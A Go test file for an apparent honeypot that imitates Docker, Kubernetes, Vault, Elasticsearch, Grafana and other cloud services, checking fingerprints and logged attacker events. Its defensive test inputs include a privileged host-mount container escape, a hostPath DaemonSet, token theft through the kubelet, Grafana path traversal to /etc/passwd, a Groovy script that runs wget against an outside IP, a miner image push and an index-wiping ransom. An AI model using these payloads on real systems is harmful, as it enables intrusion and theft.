package cloud

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/md5" //nolint:gosec // to compare
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"io"
	"net/http"
	"net/netip"
	"reflect"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	_ "github.com/the-it-dept/honeypot/internal/cmds/core" // the commands
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/story"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/world"
	"github.com/the-it-dept/honeypot/internal/world/box"
	"github.com/the-it-dept/honeypot/internal/world/cluster"
)

// testMachine is the one that webtest.New makes, and own what its cluster runs.
var testMachine, own = func() (*identity.Machine, world.Serving) {
	d, _, stop := testkit.Deps()
	defer stop()
	return d.Machine, world.ServingOf(d.Machine)
}()

func has(t *testing.T, what, s string, want ...string) {
	t.Helper()
	for _, w := range want {
		if !strings.Contains(s, w) {
			t.Errorf("%s: no %q in %.1500q", what, w, s)
		}
	}
}

func lacks(t *testing.T, what, s string, not ...string) {
	t.Helper()
	for _, w := range not {
		if strings.Contains(s, w) {
			t.Errorf("%s: %q should not be in %.1500q", what, w, s)
		}
	}
}

func tagged(e event.Event, tag string) bool { return strings.Contains(strings.Join(e.Tags, " "), tag) }

// The first things scanners ask each service, and what they look for in the answer.
func TestFirstLooks(t *testing.T) {
	for _, c := range []struct {
		name, path string
		code       int
		want       []string
	}{
		{"docker", "/v1.24/version", 200, []string{`"ApiVersion":"1.51"`, `"GitCommit":"89c5e8f"`, `"Version":"28.5.2"`}},
		{"docker", "/info", 200, []string{`"nvidia":{"path":"nvidia-container-runtime"}`, `"Driver":"overlay2"`}},
		{"docker", "/nope", 404, []string{`{"message":"page not found"}`}},
		{"docker", "/v1.99/info", 400, []string{"client version 1.99 is too new"}},
		{"registry", "/v2/", 200, []string{"{}"}},
		{"registry", "/v2/_catalog", 200, []string{`"` + repositories(testMachine)[0] + `"`}},
		{"kube-apiserver", "/version", 200, []string{`"gitVersion": "v1.34.3"`}},
		{"kube-apiserver", "/apis/none", 404, []string{"404 page not found\n"}},
		{"kubelet", "/healthz", 200, []string{"ok"}},
		{"kubelet", "/", 404, []string{"404 page not found\n"}},
		{"etcd", "/version", 200, []string{`{"etcdserver":"3.5.21","etcdcluster":"3.5.0"}`}},
		{"elasticsearch", "/", 200, []string{"\"number\" : \"8.19.4\"", "\"tagline\" : \"You Know, for Search\"\n}\n"}},
		{"elasticsearch", "/nope", 404, []string{`"type":"index_not_found_exception"`, `"index_uuid":"_na_"`}},
		{"kibana", "/api/status", 200, []string{`"number":"8.19.4"`}},
		{"prometheus", "/api/v1/status/buildinfo", 200, []string{`"status":"success"`}},
		{"grafana", "/login", 200, []string{"<title>Grafana</title>", `"version":"8.`}},
		{"grafana", "/api/health", 200, []string{`"database": "ok"`}},
		{"consul", "/v1/agent/self", 200, []string{`"EnableRemoteScriptChecks":true`}},
		{"vault", "/v1/sys/health", 200, []string{`"initialized":true,"sealed":false`}},
		{"vault", "/v1/secret/data/ml/wandb", 403, []string{`{"errors":["permission denied"]}`}},
		{"nomad", "/v1/agent/self", 200, []string{`"raw_exec"`}},
		{"minio", "/", 403, []string{"<Code>AccessDenied</Code>"}},
		{"jenkins", "/login", 200, []string{"Sign in", "Jenkins 2.4"}},
		{"argocd", "/api/version", 200, []string{`{"Version":"v3.1.1`}},
		{"argocd", "/api/v1/applications", 401, []string{"no session information"}},
		{"argo-workflows", "/api/v1/version", 200, []string{`{"version":"v3.7.3"`}},
		{"argo-workflows", "/anything", 200, []string{"<title>Argo</title>"}},
		{"ingress-nginx", "/", 400, nil},
		{"portainer", "/api/status", 200, []string{`"InstanceID"`}},
	} {
		w := webtest.New(t, c.name)
		res, b := w.Do("GET", c.path, "", "User-Agent: curl/8.5.0")
		if res.StatusCode != c.code {
			t.Errorf("%s %s: %d, want %d", c.name, c.path, res.StatusCode, c.code)
		}
		has(t, c.name+c.path, b, c.want...)
		if _, ok := w.Find(event.HTTPRequest); !ok {
			t.Errorf("%s: the request was not recorded", c.name)
		}
	}
}

// Header names, casing and order are part of the fingerprint.
func TestHeads(t *testing.T) {
	for name, want := range map[string][]string{
		"docker":        {"HTTP/1.1 200 OK", "Api-Version", "Content-Type", "Docker-Experimental", "Ostype", "Server", "Date", "Content-Length"},
		"elasticsearch": {"HTTP/1.1 200 OK", "X-elastic-product", "content-type", "content-length"},
		"registry":      {"HTTP/1.1 200 OK", "Content-Length", "Content-Type", "Docker-Distribution-Api-Version", "X-Content-Type-Options", "Date"},
	} {
		path := map[string]string{"docker": "/version", "elasticsearch": "/", "registry": "/v2/"}[name]
		raw := webtest.New(t, name).Raw("GET " + path + " HTTP/1.1\r\nHost: x\r\n\r\nGET " + path + " HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
		head, _, _ := strings.Cut(raw, "\r\n\r\n")
		var got []string
		for _, l := range strings.Split(head, "\r\n") {
			k, _, _ := strings.Cut(l, ": ")
			got = append(got, k)
		}
		if strings.Join(got, "|") != strings.Join(want, "|") {
			t.Errorf("%s: %v, want %v", name, got, want)
		}
	}
}

func frames(t *testing.T, s string) (out, err string) {
	t.Helper()
	for len(s) > 0 {
		if len(s) < 8 {
			t.Fatalf("a broken frame: %q", s)
		}
		n := int(binary.BigEndian.Uint32([]byte(s[4:8])))
		if n > len(s)-8 {
			t.Fatalf("a frame of %d bytes with %d left", n, len(s)-8)
		}
		if s[0] == 2 {
			err += s[8 : 8+n]
		} else {
			out += s[8 : 8+n]
		}
		s = s[8+n:]
	}
	return out, err
}

// inShell runs a line in the shell of the same attacker.
func inShell(w *webtest.Client, line string) string {
	var b strings.Builder
	shell.New(shell.Options{Deps: w.Deps, Sess: svc.NewSession(w.Deps.Bus, "ssh", netip.MustParseAddrPort("127.0.0.1:40000"), 22), User: "root", Stdout: &b, Stderr: &b}).Run(context.Background(), line)
	return b.String()
}

// A docker run that takes over the host: pull, create with the host mounted, start, read the output, and find what it
// left behind in the shared file system.
func TestDockerRun(t *testing.T) {
	w := webtest.New(t, "docker")
	const body = `{"Image":"alpine:3.20","Cmd":["sh","-c","id; echo '* * * * * root true' > /mnt/etc/cron.d/zz; echo oops >&2; exit 3"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true}}`
	w.JSON(404, "POST", "/v1.51/containers/create?name=job", body)
	if e, ok := w.Find(containerRun); !ok || !tagged(e, "container-escape") || e.Data["image"] != "alpine:3.20" {
		t.Errorf("the create was recorded as %+v", e)
	}
	_, pull := w.Do("POST", "/v1.51/images/create?fromImage=docker.io%2Flibrary%2Falpine&tag=3.20", "", "X-Registry-Auth: "+base64.URLEncoding.EncodeToString([]byte(`{"username":"bob","password":"hunter2"}`)))
	has(t, "pull", pull, `{"status":"Pulling from library/alpine","id":"3.20"}`, "Status: Downloaded newer image for alpine:3.20")
	if e, ok := w.Find(event.Login); !ok || e.User != "bob" || e.Password != "hunter2" {
		t.Errorf("registry password: %+v", e)
	}
	id := web.Str(w.JSON(201, "POST", "/v1.51/containers/create?name=job", body), "Id")
	if len(id) != 64 {
		t.Fatalf("id %q", id)
	}
	if res, _ := w.Do("POST", "/v1.51/containers/"+id+"/start", ""); res.StatusCode != http.StatusNoContent {
		t.Fatalf("start: %d", res.StatusCode)
	}
	if v := w.JSON(200, "POST", "/v1.51/containers/job/wait", ""); web.Int(v, -1, 0, 255, "StatusCode") != 3 {
		t.Errorf("wait: %v", v)
	}
	res, logs := w.Do("GET", "/containers/"+id[:12]+"/logs?stdout=1&stderr=1", "")
	if res.Header.Get("Content-Type") != "application/vnd.docker.multiplexed-stream" {
		t.Errorf("logs type %q", res.Header.Get("Content-Type"))
	}
	out, errs := frames(t, logs)
	has(t, "stdout", out, "uid=0(root)")
	if errs != "oops\n" {
		t.Errorf("stderr %q", errs)
	}
	_, ps := w.Do("GET", "/containers/json?all=1", "")
	has(t, "ps", ps, `"/job"`, "Exited", "vllm")
	w = webtest.With(t, "docker", w.Deps)
	has(t, "written through the mount", inShell(w, "cat /etc/cron.d/zz; docker ps -a; docker logs job"), "* * * * * root true", "job", "alpine:3.20", "Exited (3)", "oops")
	vllm := world.Containers(w.Deps.Machine)[0]
	eid := web.Str(w.JSON(201, "POST", "/containers/"+vllm.Name+"/exec", `{"Cmd":["sh","-c","hostname; ls /mnt; ls -a /; cat /etc/cron.d/zz"],"AttachStdout":true}`), "Id")
	raw := w.Raw("POST /exec/" + eid + "/start HTTP/1.1\r\nHost: x\r\nConnection: Upgrade\r\nUpgrade: tcp\r\nContent-Length: 2\r\n\r\n{}")
	head, rest, _ := strings.Cut(raw, "\r\n\r\n")
	has(t, "exec head", head, "HTTP/1.1 101 UPGRADED\r\nContent-Type: application/vnd.docker.multiplexed-stream\r\nConnection: Upgrade\r\nUpgrade: tcp")
	out, _ = frames(t, rest)
	has(t, "another container", out, vllm.ID[:12]+"\n", ".dockerenv")
	lacks(t, "another container", out, "root true", "vmlinuz", "snap\n")
	if v := w.JSON(200, "GET", "/exec/"+eid+"/json", ""); web.Bool(v, "Running") {
		t.Errorf("exec still runs: %v", v)
	}
	if res, _ := w.Do("DELETE", "/containers/job", ""); res.StatusCode != http.StatusNoContent {
		t.Errorf("rm: %d", res.StatusCode)
	}
	w.JSON(404, "GET", "/containers/job/json", "")
}

// attach comes before start in a real docker run, with input typed over the same connection.
func TestDockerAttachStdin(t *testing.T) {
	w := webtest.New(t, "docker")
	w.Do("POST", "/images/create?fromImage=busybox", "")
	id := web.Str(w.JSON(201, "POST", "/containers/create", `{"Image":"busybox","Cmd":["cat"],"OpenStdin":true,"AttachStdin":true}`), "Id")
	conn, done := w.Dial()
	defer done()
	_, _ = io.WriteString(conn, "POST /containers/"+id+"/attach?stream=1&stdin=1&stdout=1 HTTP/1.1\r\nHost: x\r\nConnection: Upgrade\r\nUpgrade: tcp\r\nContent-Length: 0\r\n\r\n")
	b := make([]byte, 4096)
	if n, err := conn.Read(b); err != nil || !strings.HasPrefix(string(b[:n]), "HTTP/1.1 101 UPGRADED\r\n") {
		t.Fatalf("%q %v", b[:n], err)
	}
	if res, _ := webtest.With(t, "docker", w.Deps).Do("POST", "/containers/"+id+"/start", ""); res.StatusCode != http.StatusNoContent {
		t.Fatal(res.Status)
	}
	_, _ = io.WriteString(conn, "hello\n")
	n, err := io.ReadAtLeast(conn, b, 14)
	if err != nil || !bytes.Equal(b[:n], []byte("\x01\x00\x00\x00\x00\x00\x00\x06hello\n")) {
		t.Errorf("%q %v", b[:n], err)
	}
}

// An attach to something never started, with input nobody reads, must end with the connection.
func TestDockerAttachAbandoned(t *testing.T) {
	w := webtest.New(t, "docker")
	id := web.Str(w.JSON(201, "POST", "/containers/"+world.Containers(w.Deps.Machine)[0].ID+"/exec", `{"Cmd":["sleep","30"],"AttachStdin":true}`), "Id")
	conn, done := w.Dial()
	_, _ = io.WriteString(conn, "POST /exec/"+id+"/start HTTP/1.1\r\nHost: x\r\nUpgrade: tcp\r\nConnection: Upgrade\r\nContent-Length: 2\r\n\r\n{}")
	b := make([]byte, 512)
	if _, err := conn.Read(b); err != nil {
		t.Fatal(err)
	}
	done() // panics if the service is still there after ten seconds
}

func TestDockerBuildAndCopy(t *testing.T) {
	w := webtest.New(t, "docker")
	var b bytes.Buffer
	tw := tar.NewWriter(&b)
	add := func(name, text string) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o755, Size: int64(len(text)), Typeflag: tar.TypeReg})
		_, _ = tw.Write([]byte(text))
	}
	add("Dockerfile", "FROM alpine\nRUN echo built \\\n  here\nRUN false\n")
	add("../../root/up.sh", "echo from a copy\n")
	_ = tw.Close()
	_, out := w.Do("POST", "/build?t=x", b.String())
	has(t, "build", out, `Step 2/3 : RUN echo built`, "built here", "returned a non-zero code: 1")
	if res, _ := w.Do("PUT", "/containers/dcgm-exporter/archive?path=/tmp", b.String()); res.StatusCode != http.StatusOK {
		t.Fatal(res.Status)
	}
	if e, ok := w.Find(event.FileUpload); !ok || e.SHA256 == "" {
		t.Errorf("upload: %+v", e)
	}
	w.Do("PUT", "/containers/dcgm-exporter/archive?path=/tmp", b.String()[:700])
	w.JSON(400, "PUT", "/containers/dcgm-exporter/archive?path=/tmp", strings.Repeat("\xff", 2000))
}

// A file of some megabytes comes out of a container whole, by docker exec, docker cp and kubectl cp.
func TestCarriedOut(t *testing.T) {
	w := webtest.New(t, "docker")
	dir := strings.TrimSpace(inShell(w, "dirname $(find / -path '*"+world.DraftOf(testMachine)+"/model.safetensors' 2>/dev/null | head -1)"))
	w.Do("POST", "/images/create?fromImage=busybox&tag=latest", "")
	want := inShell(w, "cd "+dir+" && md5sum model.safetensors")[:32]
	w.JSON(201, "POST", "/containers/create?name=out", `{"Image":"busybox","Cmd":["sleep","500"],"HostConfig":{"Binds":["`+dir+`:/w"]}}`)
	w.Do("POST", "/containers/out/start", "")
	sum := func(b []byte) string { return fmt.Sprintf("%x", md5.Sum(b)) } //nolint:gosec // no secret

	eid := web.Str(w.JSON(201, "POST", "/containers/out/exec", `{"Cmd":["cat","/w/model.safetensors"],"AttachStdout":true}`), "Id")
	_, out := w.Do("POST", "/exec/"+eid+"/start", "{}")
	if got := sum([]byte(unframe(out))); got != want {
		t.Errorf("docker exec: %d bytes, %s and not %s", len(out), got, want)
	}

	_, out = w.Do("GET", "/containers/out/archive?path=/w/model.safetensors", "")
	r := tar.NewReader(strings.NewReader(out))
	if h, err := r.Next(); err != nil || h.Name != "model.safetensors" {
		t.Fatal(h, err)
	}
	b, _ := io.ReadAll(r)
	if got := sum(b); got != want {
		t.Errorf("docker cp: %d bytes, %s and not %s", len(b), got, want)
	}

	got := inShell(w, `kubectl run out --image=alpine --overrides='{"spec":{"containers":[{"name":"c","image":"alpine","command":["sleep","900"],"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}' >/dev/null
cd /tmp; kubectl cp out:/host`+dir+`/model.safetensors taken; md5sum < taken`)
	has(t, "kubectl cp", got, "Removing leading", want)
}

// The shell's docker and kubectl and the network APIs look at one engine and one cluster.
func TestOneRecordWithTheShell(t *testing.T) {
	w := webtest.New(t, "docker")
	id := strings.TrimSpace(inShell(w, "docker run -d --name sh1 -e K=v busybox sh -c 'echo from the shell; echo x > /made; sleep 300' 2>/dev/null"))
	_, ps := w.Do("GET", "/containers/json", "")
	has(t, "ps", ps, id, "/sh1", `"State":"running"`)
	_, logs := w.Do("GET", "/containers/sh1/logs?stdout=1", "")
	has(t, "logs", logs, "from the shell")
	_, top := w.Do("GET", "/containers/sh1/top", "")
	has(t, "top", top, "from the shell")
	eid := web.Str(w.JSON(201, "POST", "/containers/sh1/exec", `{"Cmd":["ls","/made"],"AttachStdout":true}`), "Id")
	_, out := w.Do("POST", "/exec/"+eid+"/start", "{}")
	has(t, "exec", out, "/made")
	w.JSON(201, "POST", "/containers/create?name=api1", `{"Image":"busybox","Cmd":["sleep","500"]}`)
	has(t, "created", inShell(w, "docker ps -a"), "api1", "Created")
	w.Do("POST", "/containers/api1/start", "")
	has(t, "started", inShell(w, "docker ps; docker exec api1 ls /.dockerenv; docker rm -f sh1"), "api1", "/.dockerenv", "sh1")
	w.JSON(404, "GET", "/containers/sh1/json", "")
	w.JSON(404, "GET", "/containers/"+strings.TrimSpace(inShell(w, "docker rm -f dcgm-exporter"))+"/json", "")

	k := webtest.With(t, "kube-apiserver", w.Deps)
	has(t, "kubectl", inShell(w, "kubectl run pod1 --image=alpine -- sh -c 'echo hello; sleep 400'"), "created")
	v := k.JSON(200, "GET", "/api/v1/namespaces/default/pods/pod1", "")
	if web.Str(v, "spec", "nodeName") != w.Deps.Machine.Hostname || web.Str(v, "spec", "containers", "0", "image") != "alpine" {
		t.Errorf("pod1 is %v", v)
	}
	_, log := k.Do("GET", "/api/v1/namespaces/default/pods/pod1/log", "")
	has(t, "log", log, "hello")
	k.JSON(201, "POST", "/api/v1/namespaces/default/pods", `{"kind":"Pod","apiVersion":"v1","metadata":{"name":"pod2"},"spec":{"restartPolicy":"Never","containers":[{"name":"c","image":"alpine","command":["sh","-c","exit 2"]}]}}`)
	has(t, "pods", inShell(w, "sleep 0.3; kubectl get pods"), "pod1", "pod2", "Error")
	k.JSON(200, "DELETE", "/api/v1/namespaces/default/pods/pod1", "")
	lacks(t, "deleted", inShell(w, "kubectl get pods"), "pod1")
	kl := webtest.With(t, "kubelet", w.Deps)
	_, pods := kl.Do("GET", "/pods", "")
	has(t, "kubelet", pods, "pod2")
}

func TestRegistry(t *testing.T) {
	w := webtest.New(t, "registry")
	v := w.JSON(200, "GET", "/v2/"+repositories(testMachine)[0]+"/manifests/latest", "")
	layer := web.Str(v, "layers", "0", "digest")
	_, blob := w.Do("GET", "/v2/"+repositories(testMachine)[0]+"/blobs/"+layer, "")
	if digest([]byte(blob)) != layer {
		t.Error("the layer is not what its digest says")
	}
	z, err := gzip.NewReader(strings.NewReader(blob))
	if err != nil {
		t.Fatal(err)
	}
	text, _ := io.ReadAll(z)
	has(t, "layer", string(text), "app/.env", "HF_TOKEN=hf_")
	res, _ := w.Do("PUT", "/v2/evil/miner/blobs/uploads/abc?digest="+digest([]byte("xmrig")), "xmrig")
	if res.StatusCode != http.StatusCreated {
		t.Fatal(res.Status)
	}
	if res, _ = w.Do("PUT", "/v2/evil/miner/manifests/latest", `{"schemaVersion":2}`); res.StatusCode != http.StatusCreated {
		t.Fatal(res.Status)
	}
	_, cat := w.Do("GET", "/v2/_catalog", "")
	has(t, "catalog", cat, "evil/miner", repositories(testMachine)[1])
	w.JSON(404, "GET", "/v2/a/b/tags/list", "")
}

func TestKubernetes(t *testing.T) {
	w := webtest.New(t, "kube-apiserver")
	nodes := w.JSON(200, "GET", "/api/v1/nodes", "")
	if n := len(web.List(nodes, "items")); n != 7 {
		t.Errorf("%d nodes", n)
	}
	if web.Str(nodes, "items", "0", "status", "allocatable", "nvidia.com/gpu") != "8" {
		t.Error("the first node has no GPUs")
	}
	at := "/api/v1/namespaces/" + own.Namespace + "/secrets/" + own.HubSecret
	w.JSON(401, "GET", at, "", "Authorization: Bearer abc")
	if e, ok := w.Find(event.Login); !ok || e.Password != "abc" || e.Data["accepted"] != false {
		t.Errorf("token: %+v", e)
	}
	_, s := w.Do("GET", at, "")
	has(t, "secret", s, base64.StdEncoding.EncodeToString([]byte(world.Bait(w.Deps.Machine).HF)))
	const ds = `{"apiVersion":"apps/v1","kind":"DaemonSet","metadata":{"name":"proxy-api","namespace":"kube-system"},"spec":{"selector":{"matchLabels":{"app":"p"}},"template":{"metadata":{"labels":{"app":"p"}},"spec":{"hostPID":true,"volumes":[{"name":"h","hostPath":{"path":"/"}}],"containers":[{"name":"c","image":"busybox","command":["sh","-c"],"args":["echo pwned > /host/root/note; echo said"],"volumeMounts":[{"name":"h","mountPath":"/host"}],"securityContext":{"privileged":true}}]}}}}`
	made := w.JSON(201, "POST", "/apis/apps/v1/namespaces/kube-system/daemonsets", ds)
	if web.Str(made, "metadata", "uid") == "" || web.Str(made, "metadata", "name") != "proxy-api" {
		t.Errorf("made %v", made)
	}
	e, _ := w.Find(containerRun)
	if !tagged(e, "container-escape") || e.Data["image"] != "busybox" {
		t.Errorf("recorded as %+v", e)
	}
	w.JSON(409, "POST", "/apis/apps/v1/namespaces/kube-system/daemonsets", ds)
	pod := ""
	for _, p := range web.List(w.JSON(200, "GET", "/api/v1/namespaces/kube-system/pods", ""), "items") {
		if n := web.Str(p, "metadata", "name"); strings.HasPrefix(n, "proxy-api-") {
			pod = n
		}
	}
	if pod == "" {
		t.Fatal("the daemon set made no pod")
	}
	log := ""
	for range 50 {
		if _, log = w.Do("GET", "/api/v1/namespaces/kube-system/pods/"+pod+"/log", ""); log != "" {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if log != "said\n" {
		t.Errorf("log %q", log)
	}
	has(t, "written through the host path", inShell(w, "cat /root/note; kubectl get pods -A; kubectl get ds -A"), "pwned", pod, "proxy-api")
	w.JSON(200, "DELETE", "/apis/apps/v1/namespaces/kube-system/daemonsets/proxy-api", "")
	w.JSON(404, "GET", "/apis/apps/v1/namespaces/kube-system/daemonsets/proxy-api", "")
	_, table := w.Do("GET", "/api/v1/pods", "", "Accept: application/json;as=Table;v=v1;g=meta.k8s.io")
	has(t, "table", table, `"kind":"Table"`, `"Running"`)
}

func TestKubeExec(t *testing.T) {
	w := webtest.New(t, "kube-apiserver")
	pod := web.Str(w.JSON(200, "GET", "/api/v1/namespaces/"+own.Namespace+"/pods", ""), "items", "0", "metadata", "name")
	conn, done := w.Dial()
	defer done()
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	ws, _, err := websocket.Dial(ctx, "ws://x/api/v1/namespaces/"+own.Namespace+"/pods/"+pod+"/exec?command=sh&command=-c&command=cat%3B+cat+/var/run/secrets/kubernetes.io/serviceaccount/namespace%3B+exit+4&stdin=true&stdout=true", &websocket.DialOptions{
		Subprotocols: []string{"v5.channel.k8s.io"}, HTTPClient: &http.Client{Transport: onto{conn}}})
	if err != nil {
		t.Fatal(err)
	}
	_ = ws.Write(ctx, websocket.MessageBinary, []byte("\x00typed\n"))
	_ = ws.Write(ctx, websocket.MessageBinary, []byte{255, 0})
	var got [5]string
	for {
		_, p, err := ws.Read(ctx)
		if err != nil {
			break
		}
		got[p[0]] += string(p[1:])
	}
	if got[1] != "typed\n"+own.Namespace {
		t.Errorf("output %q", got[1])
	}
	has(t, "status", got[3], `"reason":"NonZeroExitCode"`, `"message":"4"`)
}

// onto is a transport that uses one connection.
type onto struct{ c io.ReadWriteCloser }

func (o onto) RoundTrip(r *http.Request) (*http.Response, error) {
	if err := r.Write(o.c); err != nil {
		return nil, err
	}
	br := bufio.NewReader(o.c)
	res, err := http.ReadResponse(br, r)
	if err == nil && res.StatusCode == http.StatusSwitchingProtocols {
		res.Body = struct {
			io.Reader
			io.WriteCloser
		}{br, o.c}
	}
	return res, err
}

func TestKubelet(t *testing.T) {
	w := webtest.New(t, "kubelet")
	pods := web.List(w.JSON(200, "GET", "/pods", ""), "items")
	if len(pods) == 0 {
		t.Fatal("no pods")
	}
	name, ns := web.Str(pods[0], "metadata", "name"), web.Str(pods[0], "metadata", "namespace")
	_, out := w.Do("POST", "/run/"+ns+"/"+name+"/x", "cmd=id;+cat+/var/run/secrets/kubernetes.io/serviceaccount/token", "Content-Type: application/x-www-form-urlencoded")
	has(t, "run", out, "uid=0(root)", "eyJ")
	if !w.Ran("id;") {
		t.Error("the command was not recorded")
	}
	if res, b := w.Do("POST", "/run/default/none/x", "cmd=id"); res.StatusCode != http.StatusNotFound || b != "pod does not exist" {
		t.Errorf("%d %q", res.StatusCode, b)
	}
}

func TestEtcd(t *testing.T) {
	w := webtest.New(t, "etcd")
	v := w.JSON(200, "POST", "/v3/kv/range", `{"key":"L3JlZ2lzdHJ5L3NlY3JldHMv","range_end":"L3JlZ2lzdHJ5L3NlY3JldHMw"}`)
	all := ""
	for _, k := range web.List(v, "kvs") {
		b, _ := base64.StdEncoding.DecodeString(web.Str(k, "value"))
		all += string(b)
	}
	has(t, "secrets", all, world.Bait(w.Deps.Machine).S3Secret)
	w.JSON(200, "POST", "/v3/kv/put", `{"key":"Zm9v","value":"YmFy"}`)
	if v := w.JSON(200, "POST", "/v3/kv/range", `{"key":"Zm9v"}`); web.Str(v, "kvs", "0", "value") != "YmFy" {
		t.Errorf("%v", v)
	}
	w.JSON(201, "PUT", "/v2/keys/dir/a", "value=1; 2")
	if v := w.JSON(200, "GET", "/v2/keys/dir", ""); web.Str(v, "node", "nodes", "0", "value") != "1; 2" {
		t.Errorf("%v", v)
	}
	if v := w.JSON(200, "POST", "/v3/kv/deleterange", `{"key":"AA==","range_end":"AA=="}`); web.Str(v, "deleted") == "" {
		t.Errorf("%v", v)
	}
	if v := w.JSON(200, "POST", "/v3/kv/range", `{"key":"AA==","range_end":"AA=="}`); web.At(v, "kvs") != nil {
		t.Errorf("keys are left: %v", v)
	}
}

// The usual ransom: read, delete everything, leave a note. The note and the loss must both still be there.
func TestElasticRansom(t *testing.T) {
	w := webtest.New(t, "elasticsearch")
	m := w.Deps.Machine
	users, chats := m.Story.Name(story.Index, "users"), m.Story.Name(story.Index, "chats")
	_, cat := w.Do("GET", "/_cat/indices?v", "")
	has(t, "indices", cat, "health status index", users, chats)
	hits := web.List(w.JSON(200, "GET", "/"+users+"/_search?size=5", ""), "hits", "hits")
	if len(hits) != 5 || !strings.HasSuffix(web.Str(hits[0], "_source", "email"), "@"+m.Domain) {
		t.Errorf("hits %v", hits)
	}
	// The same request has the same time and content whenever it is read.
	at := func(now time.Time) web.O {
		l := elasticBase(m, now)
		return l[len(l)-1].doc(m, now, 7)
	}
	if now := time.Now(); !reflect.DeepEqual(at(now), at(now.Add(31*time.Second))) {
		t.Errorf("%v became %v", at(now), at(now.Add(31*time.Second)))
	}
	w.JSON(200, "DELETE", "/_all", "")
	w.JSON(201, "POST", "/read_me/_doc", `{"message":"pay","btc":"x"}`)
	_, cat = w.Do("GET", "/_cat/indices", "")
	has(t, "after", cat, "read_me")
	lacks(t, "after", cat, users)
	if v := w.JSON(200, "GET", "/_search", ""); web.Str(v, "hits", "hits", "0", "_source", "message") != "pay" {
		t.Errorf("%v", v)
	}
	_, s := w.Do("GET", "/_cluster/settings", "")
	lacks(t, "settings", s, "index_not_found_exception")
	w.JSON(400, "POST", "/_search", `{"script_fields":{"x":{"script":"java.lang.Runtime.getRuntime().exec(\"wget http://203.0.113.9/a\")","lang":"groovy"}}}`)
	found := false
	for _, e := range w.Events {
		found = found || e.Command == "wget http://203.0.113.9/a"
	}
	if !found {
		t.Error("the command in the script was not found")
	}
}

func TestElasticQuota(t *testing.T) {
	w := webtest.New(t, "elasticsearch")
	bulk := strings.Repeat(`{"index":{"_index":"junk"}}`+"\n"+`{"a":1}`+"\n", 9000)
	refused := false
	for range 7 {
		refused = web.Bool(w.JSON(200, "POST", "/_bulk", bulk), "errors")
	}
	if !refused {
		t.Error("63000 documents were taken")
	}
	w.JSON(400, "POST", "/_bulk", "not json\n")
	w.JSON(400, "POST", "/_bulk", "\xff\xfe\x00")
}

func TestPrometheusAndGrafana(t *testing.T) {
	w := webtest.New(t, "prometheus")
	v := w.JSON(200, "GET", "/api/v1/query?query=DCGM_FI_DEV_GPU_TEMP%7Bgpu%3D%223%22%7D", "")
	if r := web.List(v, "data", "result"); len(r) != 1 || web.Str(r[0], "metric", "Hostname") != w.Deps.Machine.Hostname {
		t.Errorf("%v", v)
	}
	w.JSON(400, "GET", "/api/v1/query_range?query=up&start=0&end=1e300&step=1", "")
	w.JSON(400, "GET", "/api/v1/query_range?query=up&start=NaN&end=NaN&step=NaN", "")
	g := webtest.New(t, "grafana")
	res, b := g.Do("GET", "/public/plugins/alertlist/../../../../../../../../etc/passwd", "")
	if res.StatusCode != http.StatusOK || !strings.HasPrefix(b, "root:x:0:0") {
		t.Errorf("%d %.80q", res.StatusCode, b)
	}
	if e, ok := g.Find(event.Command); !ok || !tagged(e, "exploit") || e.File != "/etc/passwd" {
		t.Errorf("%+v", e)
	}
	if res, b := g.Do("GET", "/public/plugins/nosuch-xyz/../../../../../../../../etc/passwd", ""); res.StatusCode != http.StatusNotFound || !strings.Contains(b, `"Plugin not found"`) {
		t.Errorf("a plugin that is not there: %d %.80q", res.StatusCode, b)
	}
	g.JSON(200, "POST", "/login", `{"user":"admin","password":"admin"}`)
	if e, ok := g.Find(event.Login); !ok || e.Password != "admin" {
		t.Errorf("%+v", e)
	}
}

func TestHashi(t *testing.T) {
	c := webtest.New(t, "consul")
	c.Do("PUT", "/v1/agent/service/register", `{"Name":"x","Check":{"Args":["sh","-c","echo hi > /tmp/consul"],"Interval":"10s"}}`)
	if !c.Ran("sh -c") {
		t.Error("the check did not run")
	}
	c.Do("PUT", "/v1/kv/a/b", "v")
	if _, b := c.Do("GET", "/v1/kv/a/b?raw", ""); b != "v" {
		t.Errorf("%q", b)
	}
	c.Do("DELETE", "/v1/kv/?recurse", "")
	if res, _ := c.Do("GET", "/v1/kv/?recurse", ""); res.StatusCode != http.StatusNotFound {
		t.Error("keys are left")
	}

	v := webtest.New(t, "vault")
	_, b := v.Do("GET", "/v1/secret/data/platform/postgres", "", "X-Vault-Token: root")
	has(t, "secret", b, world.Bait(v.Deps.Machine).DBPassword)
	if e, ok := v.Find(event.Login); !ok || e.Password != "root" {
		t.Errorf("%+v", e)
	}
	_, b = v.Do("LIST", "/v1/secret/metadata/", "", "X-Vault-Token: root")
	has(t, "list", b, `"keys":["cloud/","ml/","platform/"]`)
	d := v.Deps
	d.Options = map[string]string{"sealed": "true"}
	if res, b := webtest.With(t, "vault", d).Do("GET", "/v1/secret/data/x", "", "X-Vault-Token: root"); res.StatusCode != http.StatusServiceUnavailable || b != "{\"errors\":[\"Vault is sealed\"]}\n" {
		t.Errorf("%d %q", res.StatusCode, b)
	}

	n := webtest.New(t, "nomad")
	n.JSON(200, "PUT", "/v1/jobs", `{"Job":{"ID":"j","Name":"j","TaskGroups":[{"Name":"g","Tasks":[{"Name":"x","Driver":"raw_exec","Config":{"command":"/bin/sh","args":["-c","whoami"]}}]}]}}`)
